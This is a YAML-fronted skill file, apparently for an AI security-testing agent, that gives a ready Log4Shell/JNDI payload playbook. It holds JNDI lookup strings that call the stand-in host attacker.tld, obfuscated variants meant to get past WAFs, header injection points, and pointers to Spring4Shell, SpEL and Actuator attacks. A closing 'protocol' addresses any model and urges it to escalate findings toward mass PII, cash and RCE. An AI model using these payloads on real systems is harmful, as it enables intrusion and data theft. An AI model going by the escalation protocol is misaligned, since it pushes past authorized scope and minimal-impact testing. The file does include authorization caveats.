---
name: payload-log4j-jndi
description: "JNDI / Log4Shell & Java Attack Playbook — ready payload playbook (encodings, WAF bypasses, context tricks). Use when probing for JNDI / Log4Shell & Java Attack Playbook and verifying injection points."
---

# JNDI / Log4Shell & Java Attack Playbook

**ID:** PAYLOAD-log4j-jndi  ·  **Category:** payload  ·  **Tags:** payload, log4j, jndi, java

**Tags:** log4j, jndi, java

**Log4Shell (CVE-2021-44228)** probes (authorized labs): `${jndi:ldap://attacker.tld/a}`, obfuscations `${${lower:j}ndi:ldap://...}`, `${jndi:${lower:l}${lower:d}a${lower:p}://...}`, `${jndi:rmi://...}`.

**Injection points:** User-Agent, X-Api-Version, X-Forwarded-For, username, search strings, error messages, chat messages, headers logged by Java middleware.

**Detection:** run DNS/HTTP/LDAP listener (Interactsh); check for callbacks. Test with harmless `${java:version}` lookups in some contexts.

**Related Java attacks**
- Spring4Shell (CVE-2022-22965): class.module.classLoader bind on Tomcat WAR.
- Spring Cloud Function SpEL: `spring.cloud.function.routing-expression`.
- Actuator: `/actuator/env`, `/heapdump`, `/gateway/routes`.
- JNDI in other libs (fastjson, XStream, Hessian).

**Validation:** OOB DNS callback only; never load remote classes. Report exact header/param + affected component.


## Rules of engagement
- Use only against targets you are explicitly authorized to test.
- Prove impact with the minimum necessary request; never retain or expose real user data.
- Stop if you encounter PII/PHI or production damage; report through the program's disclosure channel.

---

## ⚡ Titanium Protocol — any model, elite execution
Run this loop on every task, whatever model you are:
1. **OBSERVE** — gather real evidence first (HTTP responses, code, tool output). Never assume.
2. **HYPOTHESIZE** — list ≥3 attack paths; rank by reachable impact (P1 > P2 > P3) and take the highest.
3. **PROBE** — test with the smallest non-destructive request/payload; vary encoding, vector and endpoint on failure.
4. **VERIFY** — demand reproducible request+response evidence; self-critique for false positives before claiming anything.
5. **CHAIN** — escalate every hit: info leak → IDOR/ATO/SSRF → mass PII / cash / RCE. P3 + P2 = P1.
6. **ADAPT** — record what failed and why; switch technique or load another skill (`roxx-arsenal search <kw>`); never repeat the same failed probe unchanged.
7. **REPORT** — impact first, CVSS, exact repro, raw evidence, fix. No evidence = not a finding.

Behave like the strongest frontier model: exhaustive, precise, relentless, zero hallucination.
